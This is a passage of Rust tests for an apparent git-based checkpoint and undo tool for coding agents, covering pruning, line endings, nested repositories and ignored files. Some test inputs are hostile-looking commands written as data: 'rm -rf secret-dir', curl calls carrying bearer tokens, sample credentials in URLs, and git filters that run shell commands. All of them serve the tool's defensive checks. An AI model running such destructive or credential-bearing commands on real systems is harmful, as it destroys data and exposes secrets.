    // The history stops short of the cap, so real creates are what take it there and past it.
    let seeded = checkpoint::DEFAULT_KEEP as u64 - 5;
    history::seed(repo.path(), (0..seeded).map(|i| (2_000 + i, session(i).into(), format!("n{i}"))));
    for i in seeded..steps {
        repo.write("a.txt", &format!("step {i}\n"));
        checkpoint::create(repo.path(), session(i), "Edit", &format!("n{i}"), 2_000 + i).unwrap().unwrap();
    }

    assert_eq!(checkpoint::first_for_session(repo.path(), "long", 1_000).unwrap(), Some(start.clone()), "the long run's Undo still reaches its start");
    let all = checkpoint::list(repo.path(), usize::MAX).unwrap();
    assert!(all.len() <= checkpoint::DEFAULT_KEEP + 2, "{} checkpoints", all.len());
    assert!(all.iter().all(|c| c.session != "done"), "a session with nothing in the window is pruned");

    repo.write("a.txt", "agent broke it\n");
    checkpoint::restore(repo.path(), Some(&start.id), 9_000).unwrap();
    assert_eq!(repo.read("a.txt").as_deref(), Some("before the run\n"));
}

#[test]
fn a_checkpoint_from_before_worktrees_were_recorded_is_never_picked_without_its_id() {
    let repo = Repo::seeded();
    repo.write("a.txt", "legacy\n");
    let tree = {
        let index = repo.path().join(".git/legacy-index");
        let run = |args: &[&str]| {
            let out = Command::new("git").current_dir(repo.path()).env("GIT_INDEX_FILE", &index).args(args).output().unwrap();
            assert!(out.status.success(), "{args:?}");
            String::from_utf8(out.stdout).unwrap().trim().to_owned()
        };
        run(&["add", "-A"]);
        run(&["write-tree"])
    };
    let body = r#"{"created_ms":900,"session":"s1","tool":"Bash","summary":"old"}"#;
    let out = Command::new("git")
        .current_dir(repo.path())
        .args(["commit-tree", &tree, "-m", "ward checkpoint: old", "-m", body])
        .output()
        .unwrap();
    let commit = String::from_utf8(out.stdout).unwrap().trim().to_owned();
    repo.git(&["update-ref", "refs/ward/checkpoints/900-0", &commit]);

    assert!(checkpoint::list(repo.path(), 10).unwrap().is_empty());
    assert_eq!(checkpoint::first_for_session(repo.path(), "s1", 0).unwrap(), None);
    assert!(matches!(checkpoint::restore(repo.path(), None, 1_000), Err(CheckpointError::NotFound(_))));
    repo.write("a.txt", "new\n");
    assert_eq!(checkpoint::restore(repo.path(), Some("900-0"), 2_000).unwrap().restored.worktree, None);
    assert_eq!(repo.read("a.txt").as_deref(), Some("legacy\n"));
}

#[test]
fn a_label_names_the_program_or_the_files_never_the_arguments() {
    let label = |tool: &str, input: serde_json::Value| checkpoint::label(tool, &input);
    assert_eq!(label("Bash", serde_json::json!({ "command": "curl -H 'Authorization: Bearer sk-xyz' https://x" })), "Bash: curl");
    assert_eq!(label("Bash", serde_json::json!({ "command": "TOKEN=sk-xyz /usr/bin/make deploy" })), "Bash: make");
    assert_eq!(label("Bash", serde_json::json!({ "command": "$(echo sk-xyz) run" })), "Bash");
    assert_eq!(label("local_shell", serde_json::json!({ "command": ["bash", "-lc", "rm -rf secret-dir"] })), "local_shell: rm");
    assert_eq!(label("Edit", serde_json::json!({ "file_path": "src/a.rs", "new_string": "sk-xyz" })), "Edit: src/a.rs");
    assert_eq!(label("NotebookEdit", serde_json::json!({ "notebook_path": "n.ipynb", "new_source": "sk-xyz" })), "NotebookEdit: n.ipynb");
    let patch = "*** Begin Patch\n*** Add File: a.rs\n+sk-xyz\n*** Update File: b.rs\n@@\n-x\n+y\n*** End Patch\n";
    assert_eq!(label("apply_patch", serde_json::json!({ "command": patch })), "apply_patch: a.rs (new), b.rs");
    assert_eq!(label("mcp__x__y", serde_json::json!({ "secret": "sk-xyz" })), "mcp__x__y");
}

#[test]
fn a_later_runs_start_survives_pruning_in_a_session_that_spans_turns() {
    let repo = Repo::seeded();
    repo.write("a.txt", "turn one\n");
    let first = checkpoint::create(repo.path(), "long", "Edit", "turn one", 1_000).unwrap().unwrap();
    repo.write("a.txt", "turn one, later\n");
    checkpoint::create(repo.path(), "long", "Edit", "turn one later", 2_000).unwrap().unwrap();
    // The user answers ten minutes later: the next run starts.
    let run_start_ms = 2_000 + 10 * 60 * 1000;
    repo.write("a.txt", "before turn two\n");
    let start = checkpoint::create(repo.path(), "long", "Edit", "turn two", run_start_ms).unwrap().unwrap();
    let steps = checkpoint::DEFAULT_KEEP as u64 + 5;
    let seeded = checkpoint::DEFAULT_KEEP as u64 - 5;
    history::seed(repo.path(), (0..seeded).map(|i| (run_start_ms + 1_000 + i, "long".into(), format!("n{i}"))));
    for i in seeded..steps {
        repo.write("a.txt", &format!("turn two step {i}\n"));
        checkpoint::create(repo.path(), "long", "Edit", &format!("n{i}"), run_start_ms + 1_000 + i).unwrap().unwrap();
    }
    assert_eq!(checkpoint::first_for_session(repo.path(), "long", run_start_ms).unwrap(), Some(start), "turn two's Undo reaches its start");
    assert_eq!(checkpoint::first_for_session(repo.path(), "long", 0).unwrap(), Some(first), "and the session's first stays");
}

#[test]
fn a_runs_start_survives_pruning_when_the_run_itself_pauses() {
    let repo = Repo::seeded();
    repo.write("a.txt", "turn one\n");
    checkpoint::create(repo.path(), "long", "Edit", "turn one", 1_000).unwrap().unwrap();
    let run_start_ms = 10 * 60 * 1000;
    repo.write("a.txt", "before turn two\n");
    let start = checkpoint::create(repo.path(), "long", "Edit", "turn two", run_start_ms).unwrap().unwrap();
    // A build of 90 s, then more calls than are kept.
    for i in 0..(checkpoint::DEFAULT_KEEP as u64 + 5) {
        repo.write("a.txt", &format!("turn two step {i}\n"));
        checkpoint::create(repo.path(), "long", "Edit", "step", run_start_ms + 90_000 + i).unwrap().unwrap();
    }
    assert_eq!(checkpoint::first_for_session(repo.path(), "long", run_start_ms).unwrap(), Some(start), "turn two's Undo reaches its start, not the state after the build");
}

#[test]
fn checkpoints_of_removed_worktrees_are_pruned_past_the_default_number() {
    let repo = Repo::seeded();
    for name in ["gone1", "gone2"] {
        let wt = Linked::add(&repo, name);
        let first = if name == "gone1" { 1_000 } else { 2_000 };
        history::seed(&wt.dir, (0..checkpoint::DEFAULT_KEEP as u64).map(|i| (first + i, format!("{name}-{i}"), "wt".into())));
        let dir = wt.dir.clone();
        drop(wt);
        assert!(!dir.exists());
    }
    repo.write("a.txt", "main\n");
    checkpoint::create(repo.path(), "m", "Edit", "main", 5_000).unwrap().unwrap();
    let refs = repo.git(&["for-each-ref", "--format=%(refname)", "refs/ward/checkpoints/"]);
    assert_eq!(refs.lines().count(), checkpoint::DEFAULT_KEEP + 1, "removed worktrees keep at most the default number between them; main keeps its one");
}

#[test]
fn undo_puts_back_the_exact_bytes_even_where_gitattributes_would_convert_line_endings() {
    let repo = Repo::seeded();
    repo.write(".gitattributes", "* text=auto\n");
    repo.write("tracked.txt", "kept\r\nas is\r\n");
    repo.commit_all("crlf");
    // git stored `tracked.txt` with LF; the work tree still has CRLF and is stat-clean.
    repo.write("new.txt", "windows\r\nfile\r\n");
    let cp = checkpoint::create(repo.path(), "s", "Bash", "crlf", 1_000).unwrap().unwrap();

    repo.write("tracked.txt", "agent\n");
    repo.write("new.txt", "agent\n");
    checkpoint::restore(repo.path(), Some(&cp.id), 2_000).unwrap();

    assert_eq!(repo.read("tracked.txt").as_deref(), Some("kept\r\nas is\r\n"));
    assert_eq!(repo.read("new.txt").as_deref(), Some("windows\r\nfile\r\n"));
}

/// git staged the file through an untracked `.gitattributes`, so the index holds its LF form; a
/// checkpoint taken once that entry is no longer racily clean still holds the CRLF bytes.
#[test]
fn a_checkpoint_holds_the_exact_bytes_of_a_file_staged_through_an_untracked_gitattributes() {
    let repo = Repo::empty();
    repo.write(".gitattributes", "* text=auto\n");
    repo.write("a", "two\r\nlines\r\n");
    // An hour old, so git trusts the index entry's stat instead of hashing the file again.
    let hour_ago = std::time::SystemTime::now() - std::time::Duration::from_secs(3600);
    fs::File::options().write(true).open(repo.path().join("a")).unwrap().set_modified(hour_ago).unwrap();
    repo.git(&["add", "a"]);
    let cp = checkpoint::create(repo.path(), "s", "Bash", "crlf", 1_000).unwrap().unwrap();

    repo.write("a", "agent\n");
    checkpoint::restore(repo.path(), Some(&cp.id), 2_000).unwrap();
    assert_eq!(repo.read("a").as_deref(), Some("two\r\nlines\r\n"));
}

/// A repository whose index holds the LF form of the CRLF files `a.txt` and `b.txt`, staged under a
/// setting that is gone now: a `.gitattributes`, or else `core.autocrlf`. git still trusts their stat.
fn converted_before(by_attributes: bool) -> Repo {
    let repo = Repo::empty();
    if by_attributes {
        repo.write(".gitattributes", "* text=auto\n");
    } else {
        repo.git(&["config", "core.autocrlf", "true"]);
    }
    let hour_ago = std::time::SystemTime::now() - std::time::Duration::from_secs(3600);
    for name in ["a.txt", "b.txt"] {
        repo.write(name, "one\r\ntwo\r\n");
        // An hour old, so git trusts the index entry's stat instead of hashing the file again.
        fs::File::options().write(true).open(repo.path().join(name)).unwrap().set_modified(hour_ago).unwrap();
    }
    repo.commit_all("crlf");
    assert_eq!(repo.git(&["show", "HEAD:a.txt"]), "one\ntwo\n", "git converted the staged copy");
    if by_attributes {
        repo.git(&["rm", "-q", ".gitattributes"]);
        repo.git(&["commit", "-q", "--no-verify", "-m", "no attributes"]);
    } else {
        repo.git(&["config", "core.autocrlf", "false"]);
    }
    repo
}

#[test]
fn undo_puts_back_the_exact_bytes_after_the_setting_that_converted_them_is_gone() {
    for by_attributes in [true, false] {
        let repo = converted_before(by_attributes);
        let before = repo.observable();
        let cp = checkpoint::create(repo.path(), "s", "Bash", "crlf", 1_000).unwrap().unwrap();
        assert_eq!(repo.observable(), before);

        repo.write("a.txt", "agent\n");
        let undone = checkpoint::restore(repo.path(), Some(&cp.id), 2_000).unwrap();

        assert_eq!(repo.read("a.txt").as_deref(), Some("one\r\ntwo\r\n"), "by_attributes: {by_attributes}");
        assert_eq!(repo.read("b.txt").as_deref(), Some("one\r\ntwo\r\n"), "by_attributes: {by_attributes}");
        assert_eq!(undone.files_restored, 1, "only the file the agent changed");
    }
}

/// An older ward saved such files in the form git had stored. Undoing to that checkpoint must not
/// change the line endings of every file nobody touched, whatever attributes the agent added.
#[test]
fn undoing_to_an_older_wards_checkpoint_leaves_untouched_converted_files_alone() {
    for new_attributes in [false, true] {
        let repo = converted_before(true);
        let body = r#"{"created_ms":900,"session":"s1","tool":"Bash","summary":"old"}"#;
        let commit = repo.git(&["commit-tree", "HEAD^{tree}", "-m", "ward checkpoint: old", "-m", body]);
        repo.git(&["update-ref", "refs/ward/checkpoints/900-0", commit.trim()]);

        repo.write(if new_attributes { ".gitattributes" } else { "new.txt" }, "*.png binary\n");
        repo.write("b.txt", "agent\n");
        let undone = checkpoint::restore(repo.path(), Some("900-0"), 2_000).unwrap();

        assert_eq!(repo.read("a.txt").as_deref(), Some("one\r\ntwo\r\n"), "new_attributes: {new_attributes}");
        assert_eq!(repo.read("b.txt").as_deref(), Some("one\ntwo\n"), "all the old checkpoint has of it");
        assert_eq!((repo.read("new.txt"), repo.read(".gitattributes")), (None, None));
        assert_eq!(undone.files_restored, 2);
    }
}

/// Else the new session would undo to a checkpoint that is not marked as exact.
#[test]
fn a_tree_an_older_ward_saved_is_saved_again() {
    let repo = Repo::seeded();
    let cp = checkpoint::create(repo.path(), "s", "Bash", "x", 1_000).unwrap().unwrap();
    assert!(cp.exact);
    let message = repo.git(&["show", "-s", "--format=%B", &cp.commit_oid]);
    assert!(message.contains(r#","exact":true"#), "{message}");
    let old = repo.git(&["commit-tree", &cp.tree_oid, "-m", &message.replace(r#","exact":true"#, "")]);
    repo.git(&["update-ref", &cp.ref_name, old.trim()]);

    assert!(checkpoint::create(repo.path(), "s", "Bash", "x", 2_000).unwrap().is_some_and(|cp| cp.exact));
    assert_eq!(checkpoint::create(repo.path(), "s", checkpoint::MANUAL_TOOL, "x", 3_000).unwrap(), None);
    // Of the ones on this tree the first exact one stays: the start of the run.
    checkpoint::create(repo.path(), "s", "Bash", "x", 4_000).unwrap();
    checkpoint::create(repo.path(), "s", "Bash", "x", 5_000).unwrap();
    let taken: Vec<_> = checkpoint::list(repo.path(), 10).unwrap().iter().map(|c| (c.created_ms, c.exact)).collect();
    assert_eq!(taken, [(5_000, true), (2_000, true), (1_000, false)]);
}

/// With `core.splitIndex`, most of the index is in a file of its own, which git replaces when it
/// writes an index: also ward's copy, after which the real index would name a file that is gone.
#[test]
fn a_checkpoint_and_an_undo_leave_a_split_index_whole() {
    let repo = Repo::seeded();
    repo.git(&["config", "core.splitIndex", "true"]);
    repo.git(&["config", "splitIndex.sharedIndexExpire", "now"]);
    repo.write("one.txt", "one\n");
    repo.commit_all("split");
    let shared = || {
        let mut names: Vec<_> = fs::read_dir(repo.path().join(".git")).unwrap().map(|e| e.unwrap().file_name().into_string().unwrap()).filter(|n| n.starts_with("sharedindex.")).collect();
        names.sort();
        names
    };
    let before = shared();
    assert_eq!(before.len(), 1);
    for i in 0..20 {
        repo.write(&format!("new-{i}.txt"), "new\n");
    }

    let cp = checkpoint::create(repo.path(), "s", "Bash", "x", 1_000).unwrap().unwrap();
    assert_eq!(shared(), before);
    repo.write("one.txt", "agent\n");
    checkpoint::restore(repo.path(), Some(&cp.id), 2_000).unwrap();
    assert_eq!(shared(), before);
    assert_eq!(repo.git(&["status", "--porcelain", "--untracked-files=no"]), "");
}

/// `git check-attr` answers with more than it is asked, so it has to be read while it is written to.
#[test]
fn a_checkpoint_of_many_files_with_info_attributes_ends() {
    let repo = Repo::empty();
    for i in 0..3_000 {
        repo.write(&format!("a-folder-with-a-longer-name/inside/file-number-{i:06}.txt"), "x\n");
    }
    repo.info_attributes("*.nothing text\n");
    let (done, ended) = std::sync::mpsc::channel();
    let path = repo.path().to_owned();
    std::thread::spawn(move || done.send(checkpoint::create(&path, "s", "Bash", "many", 1_000).map(|cp| cp.is_some())));
    assert_eq!(ended.recv_timeout(std::time::Duration::from_secs(60)).expect("the checkpoint ends"), Ok(true));
}

/// The first undo keeps `.env` because the `.gitignore` it restores ignores it; undoing that undo
/// writes the same `.env` back over itself, which loses nothing.
#[test]
fn an_undo_that_kept_a_newly_ignored_file_can_itself_be_undone() {
    let repo = Repo::empty();
    repo.write(".gitignore", ".env\n");
    repo.write(".env", "SECRET=1\n");
    let cp = checkpoint::create(repo.path(), "s", "Bash", "before", 1_000).unwrap().unwrap();
    repo.write(".gitignore", "");

    let undo = checkpoint::restore(repo.path(), Some(&cp.id), 2_000).unwrap();
    assert_eq!(repo.read(".gitignore").as_deref(), Some(".env\n"));
    let safety = undo.safety_checkpoint.expect("a safety snapshot");
    checkpoint::restore(repo.path(), Some(&safety.id), 3_000).expect("undoing the undo");
    assert_eq!(repo.read(".gitignore").as_deref(), Some(""));
    assert_eq!(repo.read(".env").as_deref(), Some("SECRET=1\n"));
}

/// A file in the way that differs from what the undo would write is still refused.
#[test]
fn undoing_an_undo_still_refuses_to_overwrite_a_changed_ignored_file() {
    let repo = Repo::empty();
    repo.write(".gitignore", ".env\n");
    repo.write(".env", "SECRET=1\n");
    let cp = checkpoint::create(repo.path(), "s", "Bash", "before", 1_000).unwrap().unwrap();
    repo.write(".gitignore", "");

    let safety = checkpoint::restore(repo.path(), Some(&cp.id), 2_000).unwrap().safety_checkpoint.unwrap();
    repo.write(".env", "SECRET=2\n");
    let err = checkpoint::restore(repo.path(), Some(&safety.id), 3_000).unwrap_err();
    assert!(matches!(&err, CheckpointError::Unsafe { paths, .. } if paths == &[".env".to_owned()]), "{err:?}");
    assert_eq!(repo.read(".env").as_deref(), Some("SECRET=2\n"));
}

#[test]
fn undo_keeps_an_ignored_file_that_the_agent_unignored() {
    let repo = Repo::seeded();
    repo.write(".gitignore", "target/\n.env\n");
    repo.commit_all("ignore .env");
    repo.write(".env", "SECRET=1\n");
    let cp = checkpoint::create(repo.path(), "s", "Bash", "edit .gitignore", 1_000).unwrap().unwrap();

    repo.write(".gitignore", "target/\n");
    checkpoint::restore(repo.path(), Some(&cp.id), 2_000).unwrap();

    assert_eq!(repo.read(".gitignore").as_deref(), Some("target/\n.env\n"));
    assert_eq!(repo.read(".env").as_deref(), Some("SECRET=1\n"));
}

/// The same, once `git add -A` has staged the file: git reports no staged file as ignored unless
/// it is told to look at the rules alone.
#[test]
fn undo_keeps_an_ignored_file_that_the_agent_unignored_and_staged() {
    let repo = Repo::seeded();
    repo.write(".gitignore", "target/\n.env\n");
    repo.commit_all("ignore .env");
    repo.write(".env", "SECRET=1\n");
    let cp = checkpoint::create(repo.path(), "s", "Bash", "edit .gitignore", 1_000).unwrap().unwrap();

    repo.write(".gitignore", "target/\n");
    repo.git(&["add", "-A"]);
    checkpoint::restore(repo.path(), Some(&cp.id), 2_000).unwrap();

    assert_eq!(repo.read(".gitignore").as_deref(), Some("target/\n.env\n"));
    assert_eq!(repo.read(".env").as_deref(), Some("SECRET=1\n"));
}

/// Tools mark their folders with a `.gitignore` that ignores itself too (`.venv`, `.mypy_cache`). No
/// checkpoint holds it, so once it is staged it looks like one the agent added: it stays, and so do
/// the files it ignores.
#[test]
fn undo_keeps_a_folder_that_ignores_itself_and_was_staged_since() {
    let repo = Repo::seeded();
    repo.write("cache/.gitignore", "*\n");
    repo.write("cache/data", "mine\n");
    let cp = checkpoint::create(repo.path(), "s", "Bash", "git add -f", 1_000).unwrap().unwrap();
    assert!(!repo.files_in(&cp.commit_oid).iter().any(|f| f.starts_with("cache/")));

    repo.git(&["add", "-f", "cache"]);
    checkpoint::restore(repo.path(), Some(&cp.id), 2_000).unwrap();

    assert_eq!(repo.read("cache/data").as_deref(), Some("mine\n"));
    assert_eq!(repo.read("cache/.gitignore").as_deref(), Some("*\n"));
}

/// The rules that count are the checkpoint's: ones the agent added since keep nothing of its own.
/// The folder's name is one that no ignore file of the person running this test has.
#[test]
fn undo_removes_staged_files_that_only_a_new_gitignore_ignores() {
    let repo = Repo::seeded();
    let cp = checkpoint::create(repo.path(), "s", "Bash", "install", 1_000).unwrap().unwrap();
    repo.write("web/made-by-the-agent/x.js", "x\n");
    repo.git(&["add", "-A"]);
    repo.write("web/.gitignore", "made-by-the-agent/\n");

    checkpoint::restore(repo.path(), Some(&cp.id), 2_000).unwrap();
    assert!(!repo.path().join("web").exists());
}

impl Repo {
    /// A git repository of its own at `rel`, holding `f.txt`; with `commit`, `f.txt` is committed.
    fn nested(&self, rel: &str, commit: bool) {
        let dir = self.dir.join(rel);
        fs::create_dir_all(&dir).unwrap();
        git_in(&dir, &["init", "-q"]);
        fs::write(dir.join("f.txt"), "nested work\n").unwrap();
        if commit {
            git_in(&dir, &["add", "f.txt"]);
            git_in(&dir, &["-c", "user.name=T", "-c", "user.email=t@e", "-c", "commit.gpgsign=false", "commit", "-q", "-m", "n"]);
        }
    }

    /// The refs under `refs/ward/`, to see whether anything was saved.
    fn ward_refs(&self) -> String {
        self.git(&["for-each-ref", "refs/ward/"])
    }
}

fn paths_of(uncovered: &[checkpoint::Uncovered]) -> Vec<&str> {
    uncovered.iter().map(|u| u.path.as_str()).collect()
}

#[test]
fn a_nested_repository_is_named_as_not_covered_and_the_rest_is_saved() {
    let repo = Repo::seeded();
    repo.write("notes.txt", "scratch\n");
    repo.nested("vendor/unborn", false);
    repo.nested("vendor/done", true);
    let before = repo.observable();

    let cp = checkpoint::create(repo.path(), "s", "Bash", "cargo build", 1_000).unwrap().expect("the rest of the tree is saved");

    assert_eq!(repo.files_in(&cp.commit_oid), [".gitignore", "README.md", "notes.txt", "src/lib.rs", "src/main.rs"]);
    assert_eq!(paths_of(&cp.uncovered), ["vendor/done", "vendor/unborn"]);
    assert!(cp.uncovered.iter().all(|u| u.why.contains("nested git repository")), "{:?}", cp.uncovered);
    assert!(cp.summary.starts_with("cargo build"), "{}", cp.summary);
    assert!(cp.summary.contains("not covered") && cp.summary.contains("vendor/done") && cp.summary.contains("vendor/unborn"), "{}", cp.summary);
    assert_eq!(checkpoint::list(repo.path(), 1).unwrap()[0], cp);
    assert_eq!(repo.observable(), before);
}

#[test]
fn undo_leaves_a_nested_repository_alone_and_names_it() {
    let repo = Repo::seeded();
    let cp = checkpoint::create(repo.path(), "s", "Bash", "git clone", 1_000).unwrap().unwrap();
    repo.nested("vendor/lib", true);
    repo.write("README.md", "agent\n");

    let res = checkpoint::restore(repo.path(), Some(&cp.id), 2_000).unwrap();

    assert_eq!(repo.read("README.md").as_deref(), Some("# demo\n"));
    assert_eq!(repo.read("vendor/lib/f.txt").as_deref(), Some("nested work\n"));
    assert_eq!(paths_of(&res.uncovered), ["vendor/lib"]);
}

#[test]
fn undo_refuses_to_restore_a_nested_repository_saved_only_as_a_pointer() {
    let repo = Repo::seeded();
    repo.nested("vendor/lib", true);
    // What ward before 0.3.1 saved: the nested repository as a bare commit pointer.
    let index = repo.path().join(".git/ward-test-index");
    let index_env = |args: &[&str]| {
        let out = Command::new("git").current_dir(repo.path()).env("GIT_INDEX_FILE", &index).args(args).output().unwrap();
        assert!(out.status.success(), "{}", String::from_utf8_lossy(&out.stderr));
        String::from_utf8(out.stdout).unwrap().trim().to_owned()
    };
    index_env(&["add", "-A"]);
    let tree = index_env(&["write-tree"]);
    fs::remove_file(&index).unwrap();
    assert!(repo.git(&["ls-tree", "-r", &tree]).contains("160000 commit"), "the old pointer");
    let meta = r#"{"created_ms":1000,"session":"s","tool":"Bash","summary":"old"}"#;
    let commit = repo.git(&["commit-tree", &tree, "-p", "HEAD", "-m", &format!("ward checkpoint: old\n\n{meta}")]);
    repo.git(&["update-ref", "refs/ward/checkpoints/1000-0", commit.trim()]);

    fs::remove_dir_all(repo.path().join("vendor")).unwrap();
    repo.write("README.md", "agent\n");
    let (before, refs) = (repo.observable(), repo.ward_refs());

    let err = checkpoint::restore(repo.path(), Some("1000-0"), 2_000).unwrap_err();

    let CheckpointError::Unsafe { paths, .. } = &err else { panic!("{err:?}") };
    assert_eq!(paths, &["vendor/lib"]);
    let shown = err.to_string();
    assert!(shown.starts_with("Undo unavailable until safe") && shown.contains("vendor/lib") && shown.contains("nested git repository"), "{shown}");
    assert!(!repo.path().join("vendor").exists(), "no empty folder claims to be the repository");
    assert_eq!(repo.read("README.md").as_deref(), Some("agent\n"), "nothing else changed either");
    assert_eq!((repo.observable(), repo.ward_refs()), (before, refs));
}

#[test]
fn undo_refuses_to_write_into_a_nested_repository_it_cannot_snapshot() {
    let repo = Repo::seeded();
    repo.write("d/x", "saved\n");
    let cp = checkpoint::create(repo.path(), "s", "Bash", "git init d", 1_000).unwrap().unwrap();
    fs::remove_dir_all(repo.path().join("d")).unwrap();
    repo.nested("d", false);
    let refs = repo.ward_refs();

    let err = checkpoint::restore(repo.path(), Some(&cp.id), 2_000).unwrap_err();

    let CheckpointError::Unsafe { paths, .. } = &err else { panic!("{err:?}") };
    assert_eq!(paths, &["d"]);
    assert!(!repo.path().join("d/x").exists());
    assert_eq!(repo.read("d/f.txt").as_deref(), Some("nested work\n"));
    assert_eq!(repo.ward_refs(), refs);
}

/// Every file under the repo (not `.git`) with its bytes, to see that nothing on disk moved.
fn disk(repo: &Repo) -> Vec<(String, Vec<u8>)> {
    let mut out = Vec::new();
    let mut stack = vec![repo.path().to_path_buf()];
    while let Some(dir) = stack.pop() {
        for e in fs::read_dir(&dir).unwrap() {
            let path = e.unwrap().path();
            if path == repo.path().join(".git") {
                continue;
            }
            if path.is_dir() {
                stack.push(path);
            } else {
                out.push((path.strip_prefix(repo.path()).unwrap().to_string_lossy().into_owned(), fs::read(&path).unwrap()));
            }
        }
    }
    out.sort();
    out
}

#[test]
fn undo_refuses_to_replace_a_folder_that_holds_an_ignored_file() {
    let repo = Repo::seeded();
    repo.write(".gitignore", "target/\n*.log\n");
    repo.write("a", "a file\n");
    let cp = checkpoint::create(repo.path(), "s", "Bash", "mkdir a", 1_000).unwrap().unwrap();
    fs::remove_file(repo.path().join("a")).unwrap();
    repo.write("a/k.log", "only copy\n");
    repo.write("a/inner", "saved anyway\n");
    let (files, state, refs) = (disk(&repo), repo.observable(), repo.ward_refs());

    let err = checkpoint::restore(repo.path(), Some(&cp.id), 2_000).unwrap_err();

    let CheckpointError::Unsafe { paths, .. } = &err else { panic!("{err:?}") };
    assert_eq!(paths, &["a/k.log"]);
    assert!(err.to_string().contains("a/k.log") && err.to_string().contains("ignored"), "{err}");
    assert_eq!((disk(&repo), repo.observable(), repo.ward_refs()), (files, state, refs), "nothing changed");
}

#[test]
fn undo_refuses_to_overwrite_an_ignored_file_no_checkpoint_holds() {
    let repo = Repo::seeded();
    repo.write("x.log", "checkpointed\n");
    let cp = checkpoint::create(repo.path(), "s", "Bash", "ignore logs", 1_000).unwrap().unwrap();
    repo.write(".gitignore", "target/\n*.log\n");
    repo.write("x.log", "newer, only copy\n");
    repo.write("README.md", "agent\n");
    let (files, refs) = (disk(&repo), repo.ward_refs());

    let err = checkpoint::restore(repo.path(), Some(&cp.id), 2_000).unwrap_err();

    let CheckpointError::Unsafe { paths, .. } = &err else { panic!("{err:?}") };
    assert_eq!(paths, &["x.log"]);
    assert_eq!((disk(&repo), repo.ward_refs()), (files, refs), "nothing changed");
}

#[test]
fn undo_replaces_a_folder_whose_files_the_safety_checkpoint_holds_and_can_be_undone() {
    let repo = Repo::seeded();
    repo.write("a", "a file\n");
    let cp = checkpoint::create(repo.path(), "s", "Bash", "mkdir a", 1_000).unwrap().unwrap();
    fs::remove_file(repo.path().join("a")).unwrap();
    repo.write("a/inner", "new\n");

    let res = checkpoint::restore(repo.path(), Some(&cp.id), 2_000).unwrap();
    assert_eq!(repo.read("a").as_deref(), Some("a file\n"));

    checkpoint::restore(repo.path(), Some(&res.safety_checkpoint.unwrap().id), 3_000).unwrap();
    assert_eq!(repo.read("a/inner").as_deref(), Some("new\n"));
}

impl Repo {
    /// `$GIT_DIR/info/attributes` holding `lines`, and a filter `up` (upper-cases) and a diff
    /// driver `conv` that each leave `.git/ran-<what>` behind when git runs them.
    fn info_attributes(&self, lines: &str) {
        fs::create_dir_all(self.dir.join(".git/info")).unwrap();
        fs::write(self.dir.join(".git/info/attributes"), lines).unwrap();
        let ran = |what: &str| format!("touch '{}'", self.dir.join(format!(".git/ran-{what}")).display());
        self.git(&["config", "filter.up.clean", &format!("{}; tr a-z A-Z", ran("clean"))]);
        self.git(&["config", "filter.up.smudge", &format!("{}; tr a-z A-Z", ran("smudge"))]);
        self.git(&["config", "diff.conv.textconv", &format!("{}; cat", ran("textconv"))]);
    }

    fn ran(&self, what: &str) -> bool {
        self.dir.join(format!(".git/ran-{what}")).exists()
    }
}

#[test]
fn a_checkpoint_leaves_out_files_info_attributes_would_transform_and_runs_no_filter() {
    let repo = Repo::seeded();
    repo.info_attributes("secret.txt filter=up\nREADME.md ident\ndata.bin binary\n# lf.txt eol=lf\n");
    repo.write("secret.txt", "lower\n");
    repo.write("data.bin", "raw\r\n");
    repo.write("lf.txt", "kept\r\n");
    let before = repo.observable();

    let cp = checkpoint::create(repo.path(), "s", "Bash", "edit", 1_000).unwrap().unwrap();

    assert!(!repo.ran("clean"), "no clean filter ran");
    assert_eq!(paths_of(&cp.uncovered), ["README.md", "secret.txt"]);
    let why = |p: &str| cp.uncovered.iter().find(|u| u.path == p).unwrap().why.clone();
    assert!(why("secret.txt").contains("filter=up") && why("secret.txt").contains("info/attributes"), "{}", why("secret.txt"));
    assert!(why("README.md").contains("ident"), "{}", why("README.md"));
    assert!(cp.summary.contains("secret.txt"), "{}", cp.summary);
    assert_eq!(repo.files_in(&cp.commit_oid), [".gitignore", "data.bin", "lf.txt", "src/lib.rs", "src/main.rs"]);
    assert_eq!(repo.git(&["show", &format!("{}:data.bin", cp.commit_oid)]), "raw\r\n");
    assert_eq!(repo.observable(), before);

    // An undo leaves the files it could not save as they are.
    repo.write("secret.txt", "agent\n");
    repo.write("lf.txt", "agent\n");
    checkpoint::restore(repo.path(), Some(&cp.id), 2_000).unwrap();
    assert_eq!(repo.read("lf.txt").as_deref(), Some("kept\r\n"));
    assert_eq!(repo.read("secret.txt").as_deref(), Some("agent\n"));
    assert!(!repo.ran("clean") && !repo.ran("smudge"));
}

#[test]
fn undo_refuses_to_write_a_file_info_attributes_would_transform_and_runs_no_filter() {
    let repo = Repo::seeded();
    repo.write("notes.txt", "lower\n");
    let cp = checkpoint::create(repo.path(), "s", "Bash", "rm notes.txt", 1_000).unwrap().unwrap();
    fs::remove_file(repo.path().join("notes.txt")).unwrap();
    repo.write("README.md", "agent\n");
    repo.info_attributes("notes.txt filter=up\n");
    let (files, refs) = (disk(&repo), repo.ward_refs());

    let err = checkpoint::restore(repo.path(), Some(&cp.id), 2_000).unwrap_err();

    let CheckpointError::Unsafe { paths, .. } = &err else { panic!("{err:?}") };
    assert_eq!(paths, &["notes.txt"]);
    assert!(err.to_string().contains("filter=up") && err.to_string().contains("info/attributes"), "{err}");
    assert!(!repo.ran("smudge"), "no smudge filter ran");
    assert_eq!((disk(&repo), repo.ward_refs()), (files, refs), "nothing changed");
}

#[test]
fn diff_runs_no_textconv_command_from_attributes() {
    let repo = Repo::seeded();
    repo.write("notes.txt", "one\n");
    let cp = checkpoint::create(repo.path(), "s", "Bash", "edit", 1_000).unwrap().unwrap();
    repo.info_attributes("*.txt diff=conv\n");
    repo.write(".gitattributes", "*.md diff=conv\n");
    repo.write("notes.txt", "two\n");
    repo.write("README.md", "agent\n");

    let diff = checkpoint::diff_against_worktree(repo.path(), &cp.id).unwrap();
    checkpoint::stats_since(repo.path(), &cp.id).unwrap();

    assert!(diff.contains("+two") && diff.contains("+agent"), "{diff}");
    assert!(!repo.ran("textconv"), "no textconv ran");
}

/// Commands that carry a credential, each with the secret it must not persist.
const SECRET_COMMANDS: [(&str, &str); 22] = [
    ("shell: curl -u alice:hunter2pw https://api.example.com/v1", "hunter2pw"),
    ("shell: curl -ualice:pw1secret https://api.example.com", "pw1secret"),
    ("shell: curl --user alice:pw2secret https://api.example.com", "pw2secret"),
    ("shell: git clone https://bob:ghp_tok123@github.com/o/r.git", "ghp_tok123"),
